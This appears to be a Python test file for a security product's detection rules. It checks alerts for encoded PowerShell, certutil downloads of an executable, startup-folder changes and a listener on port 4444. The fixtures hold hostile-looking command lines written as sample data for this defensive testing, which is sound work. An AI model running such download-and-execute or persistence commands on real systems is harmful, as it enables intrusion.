from app.detection import run_detections


def event(event_type="process_start", **raw):
    return {
        "tenant_id": "tenant-demo",
        "agent_id": "agent-1",
        "hostname": "WIN-01",
        "event_type": event_type,
        "severity": "info",
        "source": "test",
        "raw_data": raw,
        "normalized": raw,
    }


def rule_ids(alerts):
    return {alert.rule_id for alert in alerts}


def test_detects_powershell_encoded_command():
    alerts = run_detections(event(name="powershell.exe", cmdline="powershell.exe -EncodedCommand SQBFAFgA"))
    assert "SF-PS-001" in rule_ids(alerts)


def test_detects_certutil_download():
    alerts = run_detections(event(name="certutil.exe", cmdline="certutil.exe -urlcache -split -f https://example.test/a.exe a.exe"))
    assert "SF-CERTUTIL-001" in rule_ids(alerts)


def test_detects_startup_folder_change():
    alerts = run_detections(event("startup_folder_change", path=r"C:\Users\alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.lnk"))
    assert "SF-STARTUP-001" in rule_ids(alerts)


def test_common_port_is_not_unusual():
    alerts = run_detections(event("listening_port", local_address="0.0.0.0:443"))
    assert "SF-NET-001" not in rule_ids(alerts)


def test_unusual_high_listening_port_alerts():
    alerts = run_detections(event("listening_port", local_address="0.0.0.0:4444"))
    assert "SF-NET-001" in rule_ids(alerts)
